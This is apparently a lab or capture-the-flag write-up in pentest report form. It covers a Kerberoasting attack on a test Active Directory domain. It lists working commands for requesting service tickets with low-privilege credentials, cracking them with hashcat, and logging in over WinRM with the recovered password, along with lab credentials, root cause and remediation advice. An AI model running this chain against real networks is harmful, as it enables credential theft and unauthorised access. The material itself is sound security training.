---
subtitle: Service changer
Type of vulnerabilities: Kerberoasting T1558.003
author: Menoret Titouan, Hamet Hugo
---

## Executive Summary

Using the credentials of `g.clooney`, a Kerberoasting attack against the domain's service accounts yielded a crackable TGS ticket. Offline cracking of the ticket recovered the cleartext password of `p.origan`, allowing direct authentication to `SIRIUS`.

## Investigation & Technical Analysis

### Technical Incident Overview

Kerberoasting of domain service accounts using low-privilege domain credentials, followed by offline hash cracking to recover a service account's cleartext password.

### Scope & Methodology

> **Prerequisites:**  
> -> Credentials: `g.clooney:CoffeeMug!1`  
> -> Scope: `10.42.0.0/24`

Tools used: `targetedKerberoast.py`, `hashcat`, `evil-winrm-py`.

### Attack Chain & Detailed Findings

As before, a time skew with the domain controller requires syncing the clock before Kerberos authentication succeeds:

```
$ faketime "$(rdate -n 10.42.0.42 -p | awk '{print $2, $3, $4}' | date -f - "+%Y-%m-%d %H:%M:%S")" zsh
```

![\[g.clooney\@HOUNDLABS.EPI\]\(pwn\) \<WriteSPN\>-> \[p.origan\@HOUNDLABS.EPI\]](../Screenshots/Pasted%20image%2020261021154430.png)

Using `g.clooney`'s credentials, we request TGS tickets for Kerberoastable accounts ([T1558.003](https://attack.mitre.org/techniques/T1558/003/)):

```
$ targetedKerberoast.py -v -d "$DOMAIN" -u g.clooney -p "CoffeeMug!1" -o Kerberoastables.txt
```

The recovered ticket is then cracked offline with `hashcat`:

```
$ hashcat -m 13100 Kerberoastables.txt wordlist.txt
```

✅ Cracking succeeds, recovering `p.origan`'s cleartext password. We use it to connect and retrieve the flag:

```
$ evil-winrm-py --ip 10.42.0.157 -u p.origan -p 'dubiousBEHAVIOR8'
evil-winrm-py PS> type /Users/p.origan/Desktop/flag15.txt
```

### Root Cause Analysis

The `p.origan` service account was configured with a weak, dictionary-crackable password. Because any authenticated domain user can request a TGS ticket for a Kerberoastable account, a low-privilege account was enough to obtain a crackable ticket and ultimately recover the cleartext password offline.

### Indicators of Compromise

- Account used for Kerberoasting: `g.clooney`
- Compromised service account: `p.origan`
- Compromised host: `SIRIUS` (10.42.0.157)

## Impact Analysis

Estimated CVSS: **High** (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H) — any authenticated domain user can obtain a crackable ticket for the service account, leading to full credential compromise once the weak password is broken offline.

## Remediation & Recommendations

- Enforce long, random passwords (25+ characters) or group Managed Service Accounts (gMSA) for service accounts to make offline cracking infeasible.
- Monitor for abnormal volumes of TGS requests (RC4 or AES) from a single account, a common Kerberoasting indicator.
